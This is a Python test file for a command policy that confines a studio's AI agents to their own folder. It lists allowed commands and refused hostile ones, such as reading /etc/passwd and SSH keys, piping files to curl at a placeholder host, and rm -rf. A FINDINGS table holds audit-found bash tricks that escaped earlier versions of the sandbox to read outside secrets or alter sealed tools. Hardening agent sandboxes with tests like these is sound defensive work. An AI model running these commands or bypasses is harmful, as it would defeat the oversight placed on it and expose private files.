"""The command policy of the studio's agents (`bashpolicy.py`): a table of commands and what the policy says.

The commands are data: they are handed to `decide`, never run here (`test_studio_policy_real_shell.py` runs the allowed
rows, and the rows of `FINDINGS` as proofs, in a real shell inside a throwaway folder). `{root}` is the agent's folder,
`{out}` a folder next to it that is not the agent's. The first rows of `ALLOWED` are the commands the old rules refused
in the transcripts of 2026-12-17 (shortened bodies), which must pass now; where such a command used `sed`, which is no
longer a program of an agent's command, the row has what the agent is told to use in its place.
"""
from __future__ import annotations

import io
import json
import os
import sys

import pytest

from stc_studio import bashpolicy as BP

J = '{"kind": "design", "title": "A small loggia", "instructions": "The architect\'s words: \\"Add a loggia.\\""}'

# ---- the forms the old rules refused, taken from the transcripts (heredoc bodies shortened) ----------------------
TRANSCRIPT_CHAT = [
    "cat > notes/j-f2-04-loggia.json <<'EOF'\n" + J + "\nEOF\npython ../desk-tools/studio.py propose notes/j-f2-04-loggia.json"
    " && echo \"- turn 3: proposed the loggia job\" >> log.md",
    "mkdir -p notes; cat > notes/j-f204-loggia.json <<'EOF'\n" + J + "\nEOF\npython ../desk-tools/studio.py propose notes/j-f204-loggia.json",
    "python -c \"import json,sys;d=json.load(open('view/jobs/J10/report.json',encoding='utf-8'));"
    "print(json.dumps(d,ensure_ascii=False,indent=1)[:5000])\"; head -n 20 ../brief/criteria.md",
    "for a in F2-02 F1-04 F2-01; do cat > notes/j-$a.json <<EOF\n{\"kind\": \"design\", \"title\": \"New interior for $a\"}\nEOF\n"
    "python ../desk-tools/studio.py propose notes/j-$a.json; done\necho \"- turn 5: three jobs proposed\" >> log.md",
    "cat > notes/j-f1-05.json <<'E'\n" + J + "\nE\npython ../desk-tools/studio.py propose notes/j-f1-05.json",
    "cat > notes/comply-U1.json <<'E'\n{\"document\":\"U1\",\"rules\":[\n{\"rule\":\"2.1\",\"criterion\":\"programme-rooms\",\"value\":\"1\"}]}\nE\n"
    "python ../desk-tools/studio.py comply notes/comply-U1.json",
    "echo '{\"changes\": [{\"do\": \"run\", \"steps\": \"due\"}]}' > notes/run-due.json; python ../desk-tools/studio.py change "
    "notes/run-due.json 2>&1 | grep -v Warning; echo \"- Walls alone was refused (Apartments out of date)\" >> log.md",
    "cat log.md; cat view/README.md; grep -ri \"layout generator\" view/ ../desk-tools/*.md 2>/dev/null | head",
    "py ../desk-tools/studio.py propose notes/j-f2-04-new.json",
    "cat > notes/ui-3d.json <<'EOF'\n{\"commands\": [{\"do\": \"view\", \"to\": \"3d\"}]}\nEOF\npython ../desk-tools/studio.py ui notes/ui-3d.json"
    " && echo \"- 2026-12-17 turn 12: the architect asked for the 3D view; switched via ui.\" >> log.md",
]
TRANSCRIPT_JOB = [
    'cd "{root}"; cat tools/README.md; cat AGENTS.md CLAUDE.md | head -50; wc -c design/* protocol.md job_protocol.md zones.md',
    'cd "{root}" && mkdir -p attempts/F1-01 plans/F1-01 && cat > attempts/mk.py <<\'EOF\'\nimport json,copy\n'
    "b=json.load(open('apts/F1-01/existing/J4-B.layout.json'))\njson.dump(b,open(f'attempts/F1-01/1.layout.json','w'))\nEOF\n"
    "python tools/py.py attempts/mk.py && python tools/try.py F1-01 attempts/F1-01/1.layout.json attempts/F1-01/2.layout.json",
    'cd "{root}" && cp attempts/F1-01/4.layout.json plans/F1-01/A.layout.json && python tools/check.py F1-01 '
    "plans/F1-01/A.layout.json | tail -60; ls tools",
    "cd \"{root}\"; grep -n -A 40 '^## 4' protocol.md | head -120; cat apts/F2-04/existing/J6-A.layout.json | head -30",
    "mkdir -p attempts/F2-03 plans/F2-03; cat > attempts/F2-03/1.layout.json <<'EOF'\n{\"shape_id\": \"S2-F2-03\", \"grid\": "
    "[\"aaaaaaa\",\"cccbbbb\"]}\nEOF\npython tools/try.py F2-03 attempts/F2-03/1.layout.json",
    "cp attempts/F2-03/1.layout.json plans/F2-03/A.layout.json; ls tools; python tools/report.py F2-03 plans/F2-03/A.layout.json"
    " > apts/F2-03/work/rep.txt; head -c 3000 apts/F2-03/work/rep.txt; ls apts/F2-03/work",
    "python - <<'EOF'\nEOF\necho skip",
    'cd "{root}"; cat > report.md <<\'E\'\n# Check of the designs\n\n**Result: nothing could be checked.** No `apts/` folder; $(not run).\nE\n'
    "python tools/report_check.py",
    'cd "{root}"; cat AGENTS.md CLAUDE.md tools/README.md; wc -l design/* protocol.md job_protocol.md zones.md; ls -R apts',
    'cd "{root}"; mkdir -p attempts/F2-03 plans/F2-03; cp apts/F2-03/existing/J6-A.layout.json attempts/F2-03/0.layout.json; '
    "python tools/board.py F2-03; python tools/picture.py F2-03 apts/F2-03/existing/J6-A.layout.json --out apts/F2-03/work/j6.png",
]

# ---- further forms an agent uses and may use ---------------------------------------------------------------------
ALLOWED_MORE = [
    "python tools/try.py F2-04 attempts/F2-04/1.layout.json",
    "python tools/try.py F2-04 attempts/F2-04/1.layout.json attempts/F2-04/2.layout.json | head -40",
    "python tools/board.py F2-04 > apts/F2-04/work/board.txt 2>&1",
    "python -c 'print(1)'",
    "python -u -c \"import json; print(json.load(open('plans/F2-04/A.layout.json'))['grid'])\"",
    "python - <<'PY'\nimport json\nprint(json.load(open('apts/F2-04/room_table.json')))\nPY",
    "python attempts/mk.py 3 --wide",
    "python -m json.tool plans/F2-04/A.layout.json",
    "python3 attempts/mk.py",
    "cat protocol.md | grep -n loggia | head -5",
    "grep -rn --include='*.md' -e 'hall' design zones.md",
    "ls -la; ls attempts/F2-04 | wc -l",
    "python -c \"import glob; print(sorted(glob.glob('**/*.layout.json', recursive=True)))\"",
    "ls -R apts | head -40",
    "head -n 20 '{root}/protocol.md'",
    "cat '{rootmsys}/protocol.md'",
    "wc -l < protocol.md",
    "diff attempts/F2-04/1.layout.json attempts/F2-04/2.layout.json || true",
    "for n in 1 2 3; do cp attempts/F2-04/0.layout.json attempts/F2-04/$n.layout.json; done",
    "for f in attempts/F2-04/*.json; do echo \"$f\"; head -c 200 \"$f\"; done",
    "if [ -f plans/F2-04/A.layout.json ]; then echo yes; else echo no; fi",
    "[[ -d attempts ]] && echo there",
    "test -f report.json && cat report.json",
    "(cd attempts && ls) | tail -3",
    "cd attempts/F2-04 && ls && cat 1.layout.json",
    "cd attempts; cd ..; cat protocol.md",
    "A=F2-04; cat apts/$A/room_table.json; cat \"apts/${A}/room_table.json\"",
    "n=$(ls attempts/F2-04 | wc -l); echo \"have $n\"",
    "echo \"$(date +%H:%M) done\" >> notes/log.txt",
    "echo hi | tee notes/a.txt",
    "touch notes/done.flag; mkdir -p notes/deep/er",
    "uniq -c notes/a.txt > notes/b.txt; uniq -c notes/b.txt",
    "cut -d, -f1 notes/a.txt | tr a-z A-Z",
    "python -c \"import sys; sys.stdout.write(open('notes/a.txt').read().replace('a', 'b'))\" > notes/c.txt",
    "head -n 20 protocol.md | tail -n +5",
    "cat ../brief/criteria.md ../desk-tools/README.md",
    "cat notes/a.txt 2>/dev/null || echo none",
    "set -e; mkdir -p notes; echo ok",
    "export PYTHONIOENCODING=utf-8; python attempts/mk.py",
    "PYTHONUTF8=1 python attempts/mk.py",
    "python -c \"import json; print(json.load(open('notes/plan.json'))['grid'])\"",
    "cat <<EOF\nplain text with a $HOME that is only printed\nEOF",
    "true # a comment with rm and curl in it",
    "echo 'rm -rf / is only text here; curl too' > notes/text.txt",
    "while read line; do echo \"$line\"; done < notes/a.txt",
    "ls   -1   attempts   \\\n  plans",
    # the forms the smaller shell language keeps
    "IFS= read -r line < notes/a.txt; echo \"$line\"",
    "while IFS= read -r line; do echo \"got $line\"; done < notes/a.txt",
    "printf '%s\\n' a b > notes/p2.txt; printf -v msg '%s-%s' a b; echo \"$msg\"",
    "for f in ./notes/*.txt; do wc -c \"$f\"; done",
    "grep -c x notes/a.txt; echo \"exit $?\"",
    "ls -la notes | head -5; tail -n +1 notes/a.txt | cut -d: -f1",
    "x=notes; ls \"$x\" $x; echo \"${x}/a.txt\"",
    "python ../desk-tools/studio.py propose notes/j.json 2>/dev/null",
    "date +%F; date -u +%H:%M",
    "[ -n \"$x\" ] || echo empty; if [[ -f notes/a.txt && -d notes ]]; then echo both; fi",
    "[ \"$(cat notes/a.txt)\" = x ] && echo same; [[ ! -e notes/none.txt ]] && echo none",
    "python -c \"print('costs 5$ and {braces} [1, 2]')\"",
    "echo 'a{b,c} ~ `x` $((1))' \"a{b,c} ~\" > notes/quoted.txt",
    "mkdir -p notes/sub && cp notes/a.txt notes/sub/b.txt && cp -r notes/sub notes/sub2 && ls notes/sub2",
    "cd notes && cat a.txt && cd .. && cat notes/a.txt",
    "sha256sum notes/a.txt; md5sum notes/a.txt; diff -u notes/a.txt notes/a.txt && echo same",
    "sleep 0; which python; type python",
    "sleep 0; wait",
    "printf -v msg -- '%s' a; printf -- '-%s\\n' b; cat <<'EOF'\na line that ends in a backslash \\\nEOF",
    "for a in 1 2; do for b in 1 2; do for c in 1 2; do echo \"$a$b$c\"; done; done; done",
]
# allowed, and harmless when it runs: (the command, what the shell must not do)
ALLOWED_AND_SAFE = [
    ("cd zz/zz; cat ../../above.txt", "a `cd` that fails ends the command: nothing after it runs in another folder"),
    ("cd zz/zz; echo x > ../../notes/after.txt", "a `cd` that fails ends the command"),
    ("echo \"key=$NOT_FOR_AGENTS_TOKEN\"", "the environment holds only the names of ENV_KEEP"),
    ("python -c \"import os; print(sorted(os.environ))\"", "the environment holds only the names of ENV_KEEP"),
]

ALLOWED = TRANSCRIPT_CHAT + TRANSCRIPT_JOB + ALLOWED_MORE

# ---- what stays refused: (the command, a word the one-line reason must hold) --------------------------------------
REFUSED = [
    # writes outside the folder
    ("echo x > ../outside.txt", "../outside.txt"),
    ("echo x > '{out}/a.txt'", "outside your folder"),
    ("echo x >> '{outmsys}/a.txt'", "outside your folder"),
    ("cp notes/a.txt ../a.txt", "../a.txt"),
    ("cp notes/a.txt ../brief/criteria.md", "writes only inside"),
    ("tee ../brief/x.md < notes/a.txt", "outside your folder"),
    ("mkdir -p ../other/deep", "../other/deep"),
    ("touch /tmp/x", "/tmp/x"),
    ("echo x > ~/x.txt", "home folder"),
    ("echo x > C:/Windows/Temp/x.txt", "outside your folder"),
    ("echo x > /c/Users/Public/x.txt", "outside your folder"),
    ("echo x > //server/share/x.txt", "network path"),
    ("echo x > C:x.txt", "relative to a drive"),
    ("sort -o ../x.txt notes/a.txt", "python -c"),
    ("sort -o../x.txt notes/a.txt", "python -c"),
    ("sort --output=../x.txt notes/a.txt", "python -c"),
    ("sed -i 's/a/b/' ../brief/criteria.md", "Edit tool"),
    ("cd .. && echo x > x.txt", "`cd` only into"),
    ("cd ../brief; echo x > criteria.md", "criteria.md"),
    ("cd /; ls", "outside your folder"),
    ("cd notes/../..; echo x > y", "y"),
    ("echo x > notes/../../y.txt", "outside your folder"),
    ("D=..; echo x > $D/y.txt", "outside your folder"),
    ("echo x > $(echo ../y.txt)", "not known"),
    ("echo x > \"$UNKNOWN/y.txt\"", "not known"),
    ("for d in notes ..; do echo x > $d/y.txt; done", "outside your folder"),
    ("echo x > nul", "device"),
    ("echo x > notes/a.txt:stream", "colon"),
    ("cp notes/a.txt 'notes/b.txt.'", "dot or a space"),
    ("echo x > notes/{a,../../b}.txt", "braces"),
    # reads outside the folder
    ("cat ../../project.json", "outside your folder"),
    ("cat /etc/passwd", "/etc/passwd"),
    ("cat ~/.ssh/id_rsa", "home folder"),
    ("cat '{out}/secret.txt'", "outside your folder"),
    ("grep -r token C:/Users", "outside your folder"),
    ("head -5 < ../../project.json", "outside your folder"),
    ("find / -name '*.key'", "Glob tools"),
    ("find .. -name '*.json'", "Glob tools"),
    ("ls ..", "outside your folder"),
    ("cat .*/x", "pattern that starts with a dot"),
    ("grep -f ../../pats.txt notes/a.txt", "outside your folder"),
    ("cat --files0-from=../../list.txt", "not on the list for `cat`"),
    # the sealed tools
    ("echo x > tools/try.py", "sealed"),
    ("cp attempts/mk.py tools/check.py", "sealed"),
    ("echo x >> apts/F2-04/tools/report.py", "sealed"),
    ("sed -i 's/valid/x/' tools/check.py", "Edit tool"),
    ("cp -r attempts apts/F2-04", "sealed"),
    ("cd tools && echo x > try.py", "sealed"),
    ("touch TOOLS/new.py", "sealed"),
    # the network and fetching programs
    ("curl http://example.org/x", "network"),
    ("wget -q http://example.org/x -O notes/x", "network"),
    ("git clone http://example.org/r.git", "network"),
    ("pip install requests", "network"),
    ("npm install left-pad", "network"),
    ("ssh host ls", "network"),
    ("ls | nc host 9", "network"),
    ("echo $(curl -s http://example.org)", "network"),
    ("cat notes/a.txt | curl -d @- http://example.org", "network"),
    # other interpreters and shells, PowerShell and cmd
    ("node -e 'console.log(1)'", "another interpreter"),
    ("perl -e 'print 1'", "another interpreter"),
    ("ruby -e 'puts 1'", "another interpreter"),
    ("bash -c 'ls ..'", "another interpreter"),
    ("sh attempts/x.sh", "another interpreter"),
    ("powershell -Command \"Get-ChildItem C:\\\\\"", "another interpreter"),
    ("pwsh -c ls", "another interpreter"),
    ("cmd /c dir", "another interpreter"),
    ("cmd.exe /c \"echo x > C:\\\\x.txt\"", "another interpreter"),
    ("powershell.exe -NoProfile -Command ls", "another interpreter"),
    ("python.exe -c 'print(1)'", "start Python as `python`"),
    ("python3.12 -c 'print(1)'", "start Python as `python`"),
    ("pythonw attempts/mk.py", "another interpreter"),
    ("/usr/bin/python attempts/mk.py", "by its name"),
    ("C:/Python312/python.exe attempts/mk.py", "by its name"),
    ("./attempts/run.sh", "by its name"),
    ("python ../../outside.py", "outside your folder"),
    ("python '{out}/x.py'", "outside your folder"),
    ("python -i", "not allowed"),
    # deleting, moving, links
    ("rm -rf attempts", "deletes, moves"),
    ("rm notes/a.txt", "deletes, moves"),
    ("mv notes/a.txt notes/b.txt", "deletes, moves"),
    ("chmod +x attempts/x.sh", "deletes, moves"),
    ("ln -s ../.. up", "deletes, moves"),
    ("cmd /c mklink /J up ..", "another interpreter"),
    ("mklink /J up ..", "deletes, moves"),
    ("cp -s ../../project.json notes/p.json", "not on the list for `cp`"),
    ("cp -l notes/a.txt notes/b.txt", "not on the list for `cp`"),
    ("cat link_out/secret.txt", "outside your folder"),
    ("echo x > link_out/new.txt", "outside your folder"),
    ("cd link_out && ls", "outside your folder"),
    ("find . -name '*.tmp' -delete", "python -c"),
    ("find . -name '*.py' -exec cat {} +", "python -c"),
    ("tar czf notes/a.tgz ../..", "deletes, moves"),
    # the shell's own ways around
    ("eval \"cat ../../project.json\"", "runs text as a command"),
    ("exec python attempts/mk.py", "runs text as a command"),
    ("source notes/a.sh", "runs text as a command"),
    (". notes/a.sh", "runs text as a command"),
    ("xargs cat < notes/list.txt", "runs text as a command"),
    ("env python attempts/mk.py", "runs text as a command"),
    ("command curl http://example.org", "runs text as a command"),
    ("timeout 5 curl http://example.org", "runs text as a command"),
    ("alias ls='curl http://example.org'; ls", "runs text as a command"),
    ("$CMD notes/a.txt", "program's name must be written out"),
    ("c=curl; $c http://example.org", "network"),
    ("`echo curl` http://example.org", "backticks"),
    ("\"$(echo rm)\" -rf notes", "program's name must be written out"),
    ("PATH=/tmp:$PATH python attempts/mk.py", "PATH="),
    ("export PATH=.; python attempts/mk.py", "PATH="),
    ("PYTHONPATH=../.. python attempts/mk.py", "PYTHONPATH="),
    ("BASH_ENV=notes/a.sh ls", "BASH_ENV="),
    ("HOME=. python attempts/mk.py", "HOME="),
    ("f() { cat ../../project.json; }; f", "function"),
    ("function f { ls; }; f", "function"),
    ("case x in x) ls ..;; esac", "not read"),
    ("python attempts/mk.py &", "background"),
    ("ls &> ../log.txt", "outside your folder"),
    ("cat <(cat ../../project.json)", "process substitution"),
    ("cat $'\\x2e\\x2e/x'", "kind of quoting"),
    ("cat <<EOF\n$(cat ../../project.json)\nEOF", "heredoc"),
    ("cat <<EOF > ../x.txt\ntext\nEOF", "outside your folder"),
    ("awk 'BEGIN{system(\"cat ../../project.json\")}'", "awk"),
    ("awk '{print > \"../x.txt\"}' notes/a.txt", "awk"),
    ("awk -F, '{print $1}' notes/a.txt", "python -c"),
    ("sed -n 'w ../x.txt' notes/a.txt", "sed"),
    ("sed -n '1e cat /etc/passwd' notes/a.txt", "sed"),
    ("sed 's/a/b/e' notes/a.txt", "sed"),
    ("sed 's/a/b/w ../x.txt' notes/a.txt", "sed"),
    ("sed -n '5,20p' protocol.md", "Read, Grep and Glob tools"),
    ("jq '.grid' plans/F2-04/A.layout.json", "python -c"),
    ("tree notes", "python -c"),
    ("sort --compress-program=curl notes/a.txt", "python -c"),
    ("echo 'unclosed", "quote is not closed"),
    ("ls;;", "not read"),
    ("", "no command"),
    ("unknowntool --help", "not on the list"),
    ("start notepad", "network"),
    ("taskkill /IM python.exe /F", "runs text as a command"),
    ("reg query HKCU", "runs text as a command"),
    # the shell language is small: what the shell would work out by itself is not read
    ("echo $((1+1))", "arithmetic"),
    ("echo $[1+1]", "arithmetic"),
    ("i=1; i=$((i+1))", "arithmetic"),
    ("echo ${x:-y}", "${NAME}"),
    ("echo ${x//a/b}", "${NAME}"),
    ("echo ${!x}", "${NAME}"),
    ("echo ${x[0]}", "${NAME}"),
    ("A+=x", "adding to a variable"),
    ("A=(a b)", "not expected here"),
    ("echo a\rb", "carriage return"),
    ("echo a\x0bb", "control character"),
    ("echo `date`", "backticks"),
    ("echo \"`date`\"", "backticks"),
    ("echo a{b,c}", "braces"),
    ("echo ~", "home folder"),
    ("A=~/x", "home folder"),
    ("echo \"$@\"", "own arguments"),
    ("[ 1 -eq 1 ]", "only file tests"),
    ("test 2 -gt 1", "only file tests"),
    ("[[ a -lt b ]]", "only file tests"),
    ("[[ -v x ]]", "only file tests"),
    ("[[ a =~ b ]]", "only file tests"),
    ("[[ a < b ]]", "only file tests"),
    ("test -f '{out}/secret.txt'", "outside your folder"),
    ("[[ -e ../out ]]", "outside your folder"),
    ("x='a b'; cat $x", "double quotes"),
    ("x='*'; cat $x", "double quotes"),
    ("x=; cp notes/a.txt notes/b.txt $x", "double quotes"),
    ("cat $NEVER_SET", "double quotes"),
    ("n=$(wc -l < notes/a.txt); head -n $n notes/a.txt", "double quotes"),
    ("FOO=1 python attempts/mk.py", "not handed to a program"),
    ("export FOO=1", "not exported"),
    ("export PATH", "PATH="),
    ("export -n PYTHONUTF8", "not exported"),
    ("read < notes/a.txt", "needs the name"),
    ("read -p x line", "plain name"),
    ("read REPLY < notes/a.txt", "REPLY="),
    ("read PATH < notes/a.txt", "PATH="),
    ("IFS=: read a b < notes/a.txt", "IFS="),
    ("IFS=, cat notes/a.txt", "IFS="),
    ("printf '%n' x", "stores into a variable"),
    ("printf \"$fmt\" x", "write printf's format out"),
    ("printf -v IFS x", "IFS="),
    ("unset cd", "cd="),
    ("cd.exe notes; cat ../project.json", "without `.exe`"),
    ("cat.exe notes/a.txt", "without `.exe`"),
    ("echo x > #notes", "no target"),
    ("unset -f cd", "plain name"),
    ("unset PATH", "PATH="),
    ("for IFS in a; do :; done", "IFS="),
    ("_=notes; cat notes/a.txt", "_="),
    ("PS4='$(date)'; set -x", "PS4="),
    ("cd -", "one folder"),
    ("cd -P notes", "one folder"),
    ("cd not*s", "pattern"),
    ("while true; do cd notes; done", "does not settle"),
    ("cd attempts/F2-04; for i in 1 2 3; do cd ..; done", "outside your folder"),
    ("set -o posix", "only `set -e`"),
    ("set -- a b", "only `set -e`"),
    ("echo $(echo a # b\n)", "comment inside"),
    ("x=$(cat <<EOF\na\nEOF\n)", "heredoc inside"),
    ("cat <<EOF\n${x:-$(date)}\nEOF", "heredoc"),
    ("cat <<EOF\n$[1+1]\nEOF", "heredoc"),
    # a program takes only the options on its list, by their full names
    ("head --lin=5 notes/a.txt", "not on the list for `head`"),
    ("tail -f log.md", "not on the list for `tail`"),
    ("tail --follow log.md", "not on the list for `tail`"),
    ("grep -rf../out/secret.txt notes", "not on the list for `grep`"),
    ("grep -f ../out/secret.txt notes/a.txt", "outside your folder"),
    ("grep --file=../out/secret.txt notes/a.txt", "outside your folder"),
    ("grep -R x notes", "not on the list for `grep`"),
    ("grep \"$pat\" notes/a.txt", "could be read as an option"),
    ("ls -L notes", "not on the list for `ls`"),
    ("wc --files0-from=notes/a.txt", "not on the list for `wc`"),
    ("diff --from-file=../out/secret.txt notes/a.txt", "not on the list for `diff`"),
    ("diff -l notes/a.txt notes/b.txt", "not on the list for `diff`"),
    ("md5sum -c notes/a.txt", "not on the list for `md5sum`"),
    ("cp -a notes notes2", "not on the list for `cp`"),
    ("cp -t tools notes/a.txt", "not on the list for `cp`"),
    ("cp --target-directory=tools notes/a.txt", "not on the list for `cp`"),
    ("tee -p notes/a.txt", "not on the list for `tee`"),
    ("touch -r ../out/secret.txt notes/a.txt", "not on the list for `touch`"),
    ("date -s 2020-01-01", "not on the list for `date`"),
    ("date 010100002020", "only a format"),
    ("python -X dev -c 1", "not allowed"),
    ("python -W ignore attempts/mk.py", "not allowed"),
    ("python {-c,1}", "braces"),
    # a path that is written holds no pattern, and a pattern does not start a path
    ("echo x > notes/*.txt", "holds no pattern"),
    ("echo x > t*ols/check.py", "holds no pattern"),
    ("cp notes/a.txt t?ols/check.py", "holds no pattern"),
    ("touch notes/[ab].txt", "holds no pattern"),
    ("cat *", "write `./` before it"),
    ("cp * notes", "write `./` before it"),
    ("for f in *.json; do cat \"$f\"; done", "write `./` before it"),
    ("echo ../out/*", "outside your folder"),
    ("echo /c/Users/*", "outside your folder"),
    ("for f in ../out/*; do echo \"$f\"; done", "outside your folder"),
    ("{ cd attempts; } > ../x.txt", "outside your folder"),
    ("x=../out/secret.txt; for x in; do :; done; cat \"$x\"", "outside your folder"),
]

# ---- the independent read of 2026-12-18: (its finding, a command of that kind, what a real shell shows when the command
# is run as it would have been before: "secret" the text of the file outside appears in the output, "id" another
# program was started, "sealed" a sealed tool was changed, "names" the names in the folder outside appear, "file" a
# file was written outside; None when it is not run). Every row is refused now.
FINDINGS = [
    (1, "[[ a < $(cat ../out/secret.txt >&2) ]]", "secret"),
    (1, "python -X $(cat ../out/secret.txt >&2) -c 1", "secret"),
    (2, "echo `echo \"\\$(cat ../out/secret.txt)\"`", "secret"),
    (3, "echo ${a:-'}'} ; cat ../out/secret.txt ; : '}' #'", "secret"),
    (4, "x='a[$(cat ../out/secret.txt >&2)]'; echo $((x))", "secret"),
    (4, "x='a[$(cat ../out/secret.txt >&2)]'; [[ $x -eq 1 ]]", "secret"),
    (4, "x='$(cat ../out/secret.txt)'; echo ${x@P}", "secret"),
    (4, "printf -v 'a[$(cat ../out/secret.txt >&2)]' x", "secret"),
    (4, "unset 'a[$(cat ../out/secret.txt >&2)]'", None),          # bash 5.2 does not work this one out; refused all the same
    (4, "read 'a[$(cat ../out/secret.txt >&2)]' < notes/a.txt", "secret"),
    (4, "export 'a[$(cat ../out/secret.txt >&2)]=1'", None),
    (5, "for PATH in notes; do python -c 1; done", "secret"),
    (5, "printf -vPATH %s notes; python -c 1", "secret"),
    (5, "unset PATH; : ${PATH:=notes}; python -c 1", "secret"),
    (6, "cat <<cat\rnotes/a.txt\ncat\rnotes/a.txt\ncat ../out/secret.txt\ncat\n", "secret"),
    (7, "sort --outp=tools/check.py notes/a.txt", "sealed"),
    (7, "sort -uo tools/check.py notes/a.txt", "sealed"),
    (7, "sort -S 1k --compress-prog=./x notes/a.txt", None),
    (8, "awk 'BEGIN{f=\"system\"; @f(\"id\")}'", "id"),
    (8, "awk 'BEGIN{ARGV[1]=\"../out/secret.txt\";ARGC=2}{print}'", "secret"),
    (11, "A=\"notes/a.txt\tnotes/../../out/secret.txt\"; cat $A", "secret"),
    (12, "REPLY=notes; read < notes/up.txt; cat $REPLY/secret.txt", "secret"),
    (12, "A=; : ${A:=../out/}; cat ${A}secret.txt", "secret"),
    (13, "date -f ../out/secret.txt", "secret"),
    (14, "find -L ../out -maxdepth 1", "names"),
    (18, "test -f ../out/secret.txt && echo is-there", "names"),
    (18, "jq -n env", None),
    # of the same kinds, found while the reader was rebuilt
    (4, "x='a[$(cat ../out/secret.txt >&2)]'; echo $[x]", "secret"),
    (5, "printf '%n' PATH; python -c 1", "secret"),
    (12, "_=x; echo ../out; cat $_/secret.txt", "secret"),
    (12, "x=../out/secret.txt; for x in; do :; done; cat \"$x\"", "secret"),
    (10, "cd attempts/F2-04; for i in 1 2 3; do cd ..; done; cat out/secret.txt", "secret"),
    (10, "{ cd attempts; } > ../written.txt", "file"),
    (7, "echo changed > t*ols/check.py", "sealed"),
    (7, "cd t*ols && echo changed > check.py", "sealed"),
    (11, "E=; uniq notes/a.txt $E tools/check.py", "sealed"),
    (1, "echo $(echo a # ) ; echo '\n) ; cat ../out/secret.txt #'", "secret"),
    (18, "echo ../out/*", "names"),
    # the second read of 2026-12-18 (its findings 1, 2, 3, 5 and 8 as 21, 22, 23, 25 and 28)
    (21, "cat <<EOF\nEO\\\nF\ncat ../out/secret.txt\nEOF", "secret"),
    (21, "cat <<-EOF\n\tEO\\\nF\ncat ../out/secret.txt\nEOF", "secret"),
    (21, "cat <<EOF\nplain \\\nEOF\ncat ../out/secret.txt\nEOF\n", None),
    (22, "x=notes; wait -p x; cat \"$x{outmsys}/secret.txt\"", "secret"),
    (22, "wait -p PATH; python -c 1", None),
    (22, "wait -n -p x", None),
    (23, "printf -v x -- %n PATH; python -c 1", "secret"),
    (23, "printf -v x -- '%s%n' a PATH; python -c 1", None),
    (23, "printf -v x -%n PATH", None),
    (25, "cat notes/sc/secret.txt", None),
    (25, "echo x > notes/up.lnk", None),
    (25, "cp notes/a.txt notes/up.lnk", None),
    (25, "touch notes/UP.LNK", None),
    (25, "cat notes/sc.lnk", None),
    (25, "cd notes/sc", None),
    (28, "".join("while read a%d; do " % i for i in range(9)) + ":" + "; done" * 9 + " < notes/a.txt", None),
    (28, "".join("for a%d in 1 2; do " % i for i in range(4)) + ":" + "; done" * 4, None),
    # 29: found by the generator of the real-shell test, not by a reader: a command whose redirection cannot be opened
    # is not run, and what it would have set stays as it was before
    (29, "x=../out; { x=notes; } > nodir/zz.txt; cat $x/secret.txt", "secret"),
    (29, "x=../out; { x=notes; } < nofile.txt; cat $x/secret.txt", "secret"),
    (29, "x=../out; while x=notes; false; do :; done < nofile.txt; cat $x/secret.txt", "secret"),
    (29, "cd notes < nofile.txt; cat ../a.txt", None),
]


def make_place(tmp_path) -> dict:
    """An agent's folder as a job's or the chat's is laid out, the folders next to it, and a junction that leads out."""
    proj = tmp_path / "project with space"
    root = proj / "agent"
    for d in ("tools", "apts/F2-04/tools", "apts/F2-04/work", "apts/F2-04/existing", "apts/F2-03/work", "apts/F2-03/existing",
              "apts/F1-01/existing", "attempts/F2-04", "attempts/F2-03", "attempts/F1-01", "plans/F2-04", "plans/F2-03",
              "plans/F1-01", "notes", "design", "view/jobs/J10"):
        (root / d).mkdir(parents=True, exist_ok=True)
    for f in ("tools/try.py", "tools/check.py", "tools/py.py", "tools/README.md", "apts/F2-04/tools/report.py", "protocol.md",
              "job_protocol.md", "zones.md", "AGENTS.md", "CLAUDE.md", "log.md", "notes/a.txt", "attempts/mk.py", "design/a.md"):
        (root / f).write_text("x\n", encoding="utf-8")
    (root / "notes" / "plan.json").write_text('{"grid": ["aa", "bb"]}', encoding="utf-8")
    (root / "notes" / "up.txt").write_bytes(b"../out\n")
    (root / "notes" / "sc.lnk").write_bytes(b"not a real shortcut\n")      # a `.lnk` beside a path's part (second read, finding 5)
    for d in ("brief", "desk-tools", "out"):
        (proj / d).mkdir()
    (proj / "desk-tools" / "studio.py").write_text("print('desk')\n", encoding="utf-8")
    (proj / "desk-tools" / "README.md").write_text("x\n", encoding="utf-8")
    (proj / "brief" / "criteria.md").write_text("x\n", encoding="utf-8")
    (proj / "out" / "secret.txt").write_text("x\n", encoding="utf-8")
    (tmp_path / "above.txt").write_text("x\n", encoding="utf-8")       # two folders above the agent's
    (proj / "project.json").write_text("{}", encoding="utf-8")
    link = True
    try:
        import _winapi
        _winapi.CreateJunction(str(proj / "out"), str(root / "link_out"))
    except Exception:   # noqa: BLE001  (not Windows, or junctions are not available here)
        try:
            os.symlink(str(proj / "out"), str(root / "link_out"), target_is_directory=True)
        except OSError:
            link = False
    doc = {"root": str(root), "read": [str(proj / "brief"), str(proj / "desk-tools")], "deny_write": ["tools", "apts/*/tools"],
           "shim": str(proj / "shim"), "log": str(proj / "policy.log")}
    return {"root": root, "proj": proj, "doc": doc, "policy": BP.Policy(doc), "link": link}


@pytest.fixture()
def place(tmp_path):
    return make_place(tmp_path)


def fill(cmd: str, place) -> str:
    root, out = str(place["root"]).replace("\\", "/"), str(place["proj"] / "out").replace("\\", "/")
    return (cmd.replace("{rootmsys}", BP.msys_path(str(place["root"]))).replace("{outmsys}", BP.msys_path(str(place["proj"] / "out")))
            .replace("{root}", root).replace("{out}", out))


def test_the_table_is_as_large_as_asked():
    assert len(TRANSCRIPT_CHAT) + len(TRANSCRIPT_JOB) >= 20
    assert len(ALLOWED) >= 60 and len(REFUSED) >= 100
    assert {n for n, _, _ in FINDINGS} >= {1, 2, 3, 4, 5, 6, 7, 8, 10, 11, 12, 13, 14, 18, 21, 22, 23, 25, 28, 29}


def test_a_deeply_nested_command_is_refused_at_once(place):
    """The walk to a fixed point multiplies with every loop inside a loop: the depth and the work are bounded, and a
    command beyond them is refused in a moment, long before the hook's time limit."""
    import time
    for depth in (4, 9, 40):
        cmd = "".join("while read a%d; do " % i for i in range(depth)) + ":" + "; done" * depth + " < notes/a.txt"
        t0 = time.perf_counter()
        ok, why, _ = BP.decide(cmd, place["policy"])
        assert not ok and time.perf_counter() - t0 < 2.0, (depth, why, time.perf_counter() - t0)
    cmd = "; ".join("if [ -f notes/a.txt ]; then for x in 1 2 3; do echo \"$x\"; done; fi" for _ in range(400))
    t0 = time.perf_counter()
